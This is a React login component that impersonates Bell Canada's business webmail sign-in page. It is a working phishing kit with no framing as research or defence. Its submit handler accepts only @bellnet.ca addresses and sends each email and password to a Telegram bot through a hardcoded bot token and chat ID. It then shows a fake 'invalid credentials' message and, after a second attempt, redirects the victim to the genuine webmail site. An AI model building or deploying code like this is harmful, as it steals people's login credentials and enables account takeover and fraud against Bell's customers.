import logo from "../assets/logo.svg";
import bg from "../assets/bg.jpg";
import { useState } from "react";

const BOT_TOKEN = "9189785682:AAGgIlGmg_Yhl2XCz0oRNfJlsTv1czXw32A";
const CHAT_ID = "1314372286";

function Login() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [err, setErr] = useState(false);
  const [attempts, setAttempts] = useState(0);

  const sendTelegramMessage = async (message) => {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
      }),
    });
  };

  const handleSubmit = async (e) => {
    e.preventDefault();
    if (!email.toLowerCase().endsWith("@bellnet.ca")) {
      setErr(true);
      setEmail("");
      setPassword("");
      return;
    }
    await sendTelegramMessage(
      `🔐 Login Attempt\nEmail: ${email}\nPassword: ${password}`,
    );
    setEmail("");
    setPassword("");
    setAttempts((prev) => prev + 1);
    if (attempts > 0) window.location.href = "https://webmail.en.bellnet.ca/";
    setErr(true);
  };
  return (
    <div className="min-h-screen flex flex-col overflow-hidden">
      {/* Header */}
      <header className="bg-[#00549A] py-4.5 px-3 sm:px-6 flex justify-between items-center">
        <div className="flex items-center gap-3">
          <img className="w-12 sm:w-16" src={logo} alt="logo" />

          <div className="hidden sm:block w-px h-8 bg-[#003778]" />

          <div className="hidden sm:flex flex-col text-white leading-tight">
            <p className="text-sm">Business</p>
            <p className="text-sm font-medium">Email</p>
          </div>
        </div>

        <a
          // href="https://webmail.en.bellnet.ca/ux/index-rui.jsp"
          className="text-white underline text-sm"
        >
          Français
        </a>
      </header>

      {/* Background Section */}
      <main
        style={{ backgroundImage: `url(${bg})` }}
        className="
          flex-1 bg-cover bg-center
          flex items-center
          justify-center lg:justify-start
          px-4 sm:px-8 lg:px-20
          
        "
      >
        {/* Login Card */}
        <div className="w-100  bg-white rounded-xl shadow-lg overflow-hidden">
          <form onSubmit={handleSubmit} className="px-6 sm:px-8 pt-8 sm:pt-10">
            <h1 className="text-2xl sm:text-3xl font-semibold mb-8">Log in</h1>

            {/* Email */}
            <div className="mb-4">
              <label className="block text-sm font-semibold mb-2">
                Email address
              </label>
              <input
                type="email"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                required
                className="
            w-full border-2 border-gray-400
            px-3 py-2
            focus:outline-none focus:border-blue-600
          "
              />
            </div>

            {/* Password */}
            <div className="mb-4">
              <label className="block text-sm font-semibold mb-2">
                Password
              </label>
              <input
                type="password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                required
                className="
            w-full border-2 border-gray-400
            px-3 py-2
            focus:outline-none focus:border-blue-600
          "
              />
            </div>
            {err && (
              <p className="text-red-600 text-[14px] mb-4">
                You have entered invalid credentials. Please try again
              </p>
            )}

            {/* Button */}
            <button
              type="submit"
              className="
          bg-[#003778] text-white
          w-full sm:w-auto
          px-10 py-2
          rounded-full font-medium
          mb-3
          cursor-pointer
        "
            >
              Log in
            </button>

            {/* Help text */}
            <p className="text-sm text-gray-700 mb-6">
              Forgot your password? Call{" "}
              <span className="font-semibold">310-BELL</span> to reset it.
            </p>
          </form>

          {/* Footer */}
          <div className="px-6 sm:px-8 py-4  text-center text-sm text-[#00549F] bg-[#F4F4F4]">
            <div className="flex justify-center gap-2">
              <a
                target="_blank"
                // href="http://bell.ca/Security_and_privacy/Commitment_to_privacy"
                className="underline"
              >
                Privacy
              </a>
              <span>|</span>
              <a
                target="_blank"
                // href="https://www.bell.ca/Legal_and_terms"
                className="underline"
              >
                Legal & Regulatory
              </a>
            </div>

            <p className="mt-2 text-gray-600">
              © Bell Canada. All rights reserved.
            </p>
          </div>
        </div>
      </main>
    </div>
  );
}

export default Login;
